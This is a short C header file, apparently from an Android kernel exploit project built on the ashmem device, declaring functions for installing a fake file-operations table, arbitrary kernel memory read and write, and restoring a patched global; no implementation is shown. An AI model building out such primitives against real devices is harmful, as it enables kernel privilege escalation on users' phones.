#ifndef TAS305_ASHMEM_BRIDGE_H
#define TAS305_ASHMEM_BRIDGE_H

#include <stddef.h>
#include <stdint.h>
#include <sys/types.h>

int open_ashmem_device(char path_out[256]);
int install_fake_fops_blob(int holder_fd, uint64_t fake_fops);
ssize_t kernel_read_data(int fd, uint64_t address, void *data, size_t length);
ssize_t kernel_write_data(int fd, uint64_t address, const void *data,
                          size_t length);
int bridge_open_and_prove(uint64_t fake_fops, uint64_t write_target,
                          int *bridge_fd_out);
int bridge_restore_global(int bridge_fd);

#endif
